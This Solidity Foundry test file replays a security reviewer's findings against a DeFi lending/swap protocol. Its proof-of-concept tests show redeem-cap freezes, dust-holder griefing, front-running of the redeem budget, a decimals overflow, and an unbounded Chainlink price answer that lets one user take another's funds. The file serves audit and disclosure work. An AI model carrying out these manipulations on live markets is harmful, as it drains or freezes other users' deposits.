// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import "../C/BaseC.sol";
import {LSErrors} from "src/lex/latentswap/libraries/LSErrors.sol";
import {stdError} from "forge-std/StdError.sol";

contract TokBigDecP2 is ERC20 {
    constructor() ERC20("BIG", "BIG") {}
    function decimals() public pure override returns (uint8) { return 80; }
}

/// Prover P2 replays of reviewer C's tests (copied verbatim from test/review/C, read-only there).
/// Real: Covenant, LatentSwapLEX(+libs), SynthToken, CovenantCurator, ChainlinkOracle. Mocked: feed, ERC20s.
contract ProveP2Etwap is BaseC {
    function setUp() public { _deploy(30, 8000, 1.2e18, 365 days, 18, 6, 3000e8); }


    /// C-S01 probe: a large holder leaves via the full-redeem branch (no redeem cap). The ETWAP keeps the old,
    /// large market size; the next depositors cannot redeem ANY part of their position until the ETWAP decays.
    function test_CS01_staleEtwapAfterFullExitBlocksPartialRedeems() public {
        // eve is alone in the market with 1000 WETH for 6 hours
        (uint256 ea, uint256 ez) = _mint(eve, 1000e18);
        for (uint256 i; i < 12; i++) { _tick(30 minutes); _update(); }
        emit log_named_uint("ETWAP before eve exits", _etwap());
        // eve leaves in one call (full redeem branch, no cap)
        _redeem(eve, ea, ez);
        assertEq(_baseSupply(), 0);
        // two users join right after (next block)
        _tick(12);
        (uint256 aa, uint256 az) = _mint(alice, 10e18);
        (uint256 ba, uint256 bz) = _mint(bob, 10e18);
        ba; bz;
        emit log_named_uint("ETWAP after the new deposits", _etwap());
        // alice tries to take out 10% of her position: blocked by the cap
        (bool ok, bytes4 sel, ) = _tryRedeem(alice, aa / 10, az / 10);
        assertFalse(ok);
        assertEq(sel, LSErrors.E_LEX_RedeemCapExceeded.selector);
        // harm in numbers: every public way out for alice and bob fails right now
        assertEq(_baseSupply(), 20e18, "20 WETH of alice+bob in the market");
        {
            uint256 snapC = vm.snapshot();
            (bool okX, , ) = _tryRedeem(alice, aa, az);
            assertFalse(okX, "alice full-position redeem reverts");
            (okX, , ) = _tryRedeem(bob, ba, bz);
            assertFalse(okX, "bob full-position redeem reverts");
            (okX, , ) = _tryRedeem(alice, aa / 100, az / 100);
            assertFalse(okX, "even a 1% redeem reverts");
            okX = _trySwapC(alice, AssetType.LEVERAGE, AssetType.BASE, aa / 100);
            assertFalse(okX, "aToken -> base swap reverts");
            okX = _trySwapC(alice, AssetType.DEBT, AssetType.BASE, az / 100);
            assertFalse(okX, "zToken -> base swap reverts");
            vm.revertTo(snapC);
        }
        // count how long alice must wait until a 10% redeem is accepted (market active: updates every 10 min)
        uint256 waited;
        while (!ok && waited < 2 days) {
            _tick(10 minutes); waited += 10 minutes; _update();
            (ok, , ) = _tryRedeem(alice, aa / 10, az / 10);
        }
        emit log_named_uint("seconds alice waited for a 10% redeem", waited);
        assertTrue(ok);
        assertGt(waited, 2 hours, "blocked for more than 2 hours");
        assertEq(waited, 13800, "20 WETH (100% of alice's and bob's deposits) frozen for 3h50m; temporary, no loss");
    }

    function _trySwapC(address who, AssetType i, AssetType o, uint256 amt) internal returns (bool ok) {
        vm.prank(who);
        try cov.swap(SwapParams({marketId: mid, marketParams: mp, assetIn: i, assetOut: o, to: who, amountSpecified: amt,
            amountLimit: 0, isExactIn: true, data: "", msgValue: 0})) returns (uint256) { ok = true; } catch {}
    }

    /// control: same two deposits in a market with no history: a 10% redeem works at once
    function test_CS01_control_freshMarket() public {
        _tick(12);
        (uint256 aa, uint256 az) = _mint(alice, 10e18);
        _tick(12);
        (bool ok, , ) = _tryRedeem(alice, aa / 10, az / 10);
        assertTrue(ok);
    }

    /// C-S02 probe: a dust holder (another user acting first) keeps the last real holder out of the full-redeem
    /// branch; the redeem cap then forces the holder to leave in ~25% chunks over many hours. Delay only, no loss.
    function test_CS02_dustHolderForcesChunkedExit() public {
        (uint256 ba, uint256 bz) = _mint(bob, 100e18);
        for (uint256 i; i < 12; i++) { _tick(30 minutes); _update(); }
        // control: with no dust holder bob leaves in one call (full-redeem branch)
        uint256 snapC = vm.snapshot();
        _tick(12);
        uint256 outOne = _redeem(bob, ba, bz);
        vm.revertTo(snapC);
        // eve keeps a dust position (1e12 wei of WETH, ~0.003 USD)
        _mint(eve, 1e12);
        _tick(12);
        (bool ok, bytes4 sel, ) = _tryRedeem(bob, ba, bz);
        assertFalse(ok, "bob cannot leave in one call");
        assertEq(sel, LSErrors.E_LEX_RedeemCapExceeded.selector);
        // bob exits in chunks of 20% of his remaining position, one try every 30 minutes
        uint256 start = block.timestamp; uint256 steps;
        while (aTok.balanceOf(bob) > 0 && block.timestamp - start < 10 days) {
            _tick(30 minutes); _update();
            uint256 a = aTok.balanceOf(bob); uint256 z = zTok.balanceOf(bob);
            (ok, , ) = _tryRedeem(bob, a, z); // try everything first
            if (!ok) { (ok, , ) = _tryRedeem(bob, a / 5, z / 5); }
            if (ok) steps++;
        }
        emit log_named_uint("hours for bob to exit", (block.timestamp - start) / 1 hours);
        emit log_named_uint("successful redeem calls", steps);
        emit log_named_uint("bob base back (wei)", base.balanceOf(bob) - (1e40 - 100e18));
        assertEq(aTok.balanceOf(bob), 0, "bob eventually leaves");
        assertGt(block.timestamp - start, 6 hours);
        // harm in numbers: chunked exit vs one-call exit without the dust holder
        uint256 back = base.balanceOf(bob) - (1e40 - 100e18);
        emit log_named_uint("bob one-call exit, no dust holder (wei)", outOne);
        emit log_named_uint("bob shortfall from forced chunking (wei)", outOne - back);
        emit log_named_uint("base left in market (wei)", _baseSupply());
        emit log_named_uint("protocol fee growth (wei)", cov.getMarketState(mid).protocolFeeGrowth);
        uint256 eveA = aTok.balanceOf(eve); uint256 eveZ = zTok.balanceOf(eve);
        uint256 eveOut = _redeem(eve, eveA, eveZ);
        emit log_named_uint("eve dust redeem out (wei)", eveOut);
        assertEq(outOne, 100e18, "control: bob gets his 100 WETH back in one call");
        assertEq(outOne - back, 2810933564413619, "bob loses 0.00281 WETH (28 ppm of his 100 WETH) through the forced chunked exit");
        assertEq(eveOut - 1e12, 2810933564413619, "eve's 1e12 wei dust position takes exactly bob's shortfall");
    }
}

contract ProveP2SeenC is BaseC {
    function setUp() public { _deploy(30, 8000, 1.2e18, 30 days, 18, 6, 3000e8); }


    /// C-S05: the redeem cap is a shared per-market budget; another holder acting first (front-run) uses it up
    /// and a pending redeem reverts. Cost to the front-runner: swap fees on its own redeem/re-mint.
    function test_CS05_redeemCapBudgetFrontRun() public {
        _tick(12);
        (uint256 ea, uint256 ez) = _mint(eve, 1e18);
        for (uint256 i; i < 12; i++) { _tick(30 minutes); _update(); }
        _mint(alice, 1e18);
        for (uint256 i; i < 12; i++) { _tick(30 minutes); _update(); }
        (ea, ez) = (aTok.balanceOf(eve), zTok.balanceOf(eve));
        uint256 aa = aTok.balanceOf(alice); uint256 az = zTok.balanceOf(alice);
        // alice alone could redeem 40% of her position (20% of the market)
        uint256 snap = vm.snapshot();
        (bool ok, , ) = _tryRedeem(alice, (aa * 4) / 10, (az * 4) / 10);
        assertTrue(ok, "alone: alice's 20%-of-market redeem passes");
        vm.revertTo(snap);
        // eve front-runs with a 20%-of-market redeem of her own, alice's call now reverts
        uint256 eveBase0 = base.balanceOf(eve);
        _redeem(eve, (ea * 4) / 10, (ez * 4) / 10);
        bytes4 sel;
        (ok, sel, ) = _tryRedeem(alice, (aa * 4) / 10, (az * 4) / 10);
        assertFalse(ok);
        assertEq(sel, LSErrors.E_LEX_RedeemCapExceeded.selector);
        // eve re-enters in the same block (mint cap allows it)
        _mint(eve, base.balanceOf(eve) - eveBase0);
        emit log_named_uint("eve aToken change (wei)", ea - aTok.balanceOf(eve));
        emit log_named_uint("eve zToken change (wei)", ez - zTok.balanceOf(eve));
    }

    /// C-S06: default noCapLimit computes 10 ** baseDecimals; a base token reporting > 77 decimals makes
    /// createMarket revert (overflow) instead of falling back. Irregular token, creation-only.
    function test_CS06_hugeDecimalsBreakCreateMarket() public {
        TokBigDecP2 big = new TokBigDecP2();
        MarketParams memory p = MarketParams({baseToken: address(big), quoteToken: address(quote), curator: address(cur), lex: address(lex)});
        vm.expectRevert();
        cov.createMarket(p, "");
    }

    /// C-S06 precise: the revert is an arithmetic panic (10 ** 80 overflows), not the fallback.
    function test_CS06_panicNotFallback() public {
        TokBigDecP2 big = new TokBigDecP2();
        MarketParams memory p = MarketParams({baseToken: address(big), quoteToken: address(quote), curator: address(cur), lex: address(lex)});
        vm.expectRevert(stdError.arithmeticError);
        cov.createMarket(p, "");
    }
}

contract ProveP2ZeroLiq is BaseC {
    function setUp() public { _deploy(30, 8000, 1.2e18, 365 days, 18, 6, 3000e8); }


    function test_CS03_zeroLiquidityPartialZRedeemReverts() public {
        _tick(12);
        (uint256 a0, uint256 z0) = _mint(alice, 10e18);
        // alice sells half of her position to bob off-market (ordinary ERC20 transfers)
        vm.startPrank(alice); aTok.transfer(bob, a0 / 2); zTok.transfer(bob, z0 / 2); vm.stopPrank();
        uint256 az = zTok.balanceOf(alice); uint256 bz = zTok.balanceOf(bob);
        _tick(1 hours);
        // the base asset collapses to the lowest price the oracle path still accepts (feed answer = 1, 1e-8 USD)
        _price(1);
        _update();
        LexState memory st = lex.getLexState(mid);
        emit log_named_uint("lastSqrtPriceX96 after collapse", st.lastSqrtPriceX96);
        assertEq(uint256(st.lastSqrtPriceX96), FixedPoint.Q96, "liquidity == 0 branch sets price to Q96");
        // alice cannot redeem even a fifth of her zTokens (10% of supply, inside the redeem cap)
        (bool ok, bytes4 sel, ) = _tryRedeem(alice, 0, az / 5);
        assertFalse(ok);
        assertEq(sel, LSErrors.E_LEX_ActionNotAllowedGivenLTVlimit.selector, "partial zToken redeem reverts");
        // nor can bob
        (ok, sel, ) = _tryRedeem(bob, 0, bz / 5);
        assertFalse(ok);
        assertEq(sel, LSErrors.E_LEX_ActionNotAllowedGivenLTVlimit.selector);
        // harm in numbers: alice's half of the base is frozen; every public way out for her fails
        {
            uint256 aa = aTok.balanceOf(alice);
            uint256 snapZ = vm.snapshot();
            (ok, , ) = _tryRedeem(alice, aa, az);
            assertFalse(ok, "alice redeem of her whole a+z position reverts");
            (ok, , ) = _tryRedeem(alice, 0, az);
            assertFalse(ok, "alice redeem of all her zTokens reverts");
            (ok, , ) = _tryRedeem(alice, aa, 0);
            assertFalse(ok, "alice aToken-only redeem reverts");
            assertFalse(_trySwapZ(alice, AssetType.DEBT, AssetType.BASE, az / 5), "zToken -> base swap reverts");
            assertFalse(_trySwapZ(alice, AssetType.LEVERAGE, AssetType.BASE, aa / 5), "aToken -> base swap reverts");
            vm.revertTo(snapZ);
            uint256 aliceShare = (_baseSupply() * az) / zTok.totalSupply();
            emit log_named_uint("alice base share frozen (wei)", aliceShare);
            assertEq(_baseSupply(), 10e18);
            assertEq(aliceShare, 5000000000204510693, "5.0 WETH (50% of the market, all of alice's remaining deposit) frozen while the feed reads 1");
        }
        // a holder of all zTokens can: bob buys alice's zTokens off-market and takes the whole base supply
        vm.prank(alice); zTok.transfer(bob, az);
        uint256 baseLeft = _baseSupply();
        (ok, , ) = _tryRedeem(bob, 0, zTok.balanceOf(bob));
        assertTrue(ok);
        emit log_named_uint("base taken by holder of all zTokens", baseLeft);
        assertEq(_baseSupply(), 0);
    }

    function _trySwapZ(address who, AssetType i, AssetType o, uint256 amt) internal returns (bool ok) {
        vm.prank(who);
        try cov.swap(SwapParams({marketId: mid, marketParams: mp, assetIn: i, assetOut: o, to: who, amountSpecified: amt,
            amountLimit: 0, isExactIn: true, data: "", msgValue: 0})) returns (uint256) { ok = true; } catch {}
    }

    /// C-S07 / D-S01: the Chainlink adapter accepts any positive answer (no min/max bound) and has no
    /// sequencer-uptime input; the market runs mint/update on an answer of 1 (1e-8 USD per WETH).
    function test_CS07_chainlinkAcceptsAnyPositiveAnswer() public {
        _tick(12);
        (uint256 aA, uint256 aZ) = _mint(alice, 10e18);
        _tick(1 hours);
        uint256 snapH = vm.snapshot();
        _price(1);
        // answer 1 is accepted: 1e26 wei WETH (1e8 WETH) quotes to 1 USDC (1e6)
        assertEq(orc.getQuote(1e26, address(base), address(quote)), 1e6);
        // and the market keeps operating on it (updateState succeeds, base supply unchanged)
        uint256 supplyBefore = _baseSupply();
        _update();
        assertEq(_baseSupply(), supplyBefore);
        emit log_named_uint("lastSqrtPriceX96 at answer 1", lex.getLexState(mid).lastSqrtPriceX96);
        // a clamped-high answer (stale minAnswer/maxAnswer style) is just as accepted: 1e12 USD per WETH
        _price(1e20);
        assertEq(orc.getQuote(1e18, address(base), address(quote)), 1e18);
        // harm in numbers (step 05b): back to the state before the bogus answers. The feed (external, not the
        // attacker) reports one unbounded/clamped answer (1e12 USD per WETH); an ordinary user, eve, buys zTokens
        // at that price and sells them back once the feed is correct again. The loss falls on alice.
        vm.revertTo(snapH);
        uint256 snapF = vm.snapshot();
        uint256 aliceFair = _redeem(alice, aA, aZ); // alice's exit with an honest feed
        vm.revertTo(snapF);
        uint256 eve0 = base.balanceOf(eve);
        _price(1e20);
        _swap(eve, AssetType.BASE, AssetType.DEBT, 1e9, true); // eve pays 1e9 wei
        _price(3000e8);
        _swap(eve, AssetType.DEBT, AssetType.BASE, zTok.balanceOf(eve), true);
        uint256 aliceAfter = _redeem(alice, aA, aZ);
        uint256 eveGain = base.balanceOf(eve) - eve0;
        emit log_named_uint("alice exit, honest feed (wei)", aliceFair);
        emit log_named_uint("alice exit after one bogus answer (wei)", aliceAfter);
        emit log_named_uint("eve net gain (wei)", eveGain);
        assertEq(aliceFair, 10e18, "alice would get her 10 WETH back");
        assertEq(aliceFair - aliceAfter, 395984463045524988, "alice loses 0.3960 WETH (3.96% of her 10 WETH deposit)");
        assertEq(eveGain, 395984463045524988, "eve gains exactly what alice loses, for 1e9 wei paid");
    }
}
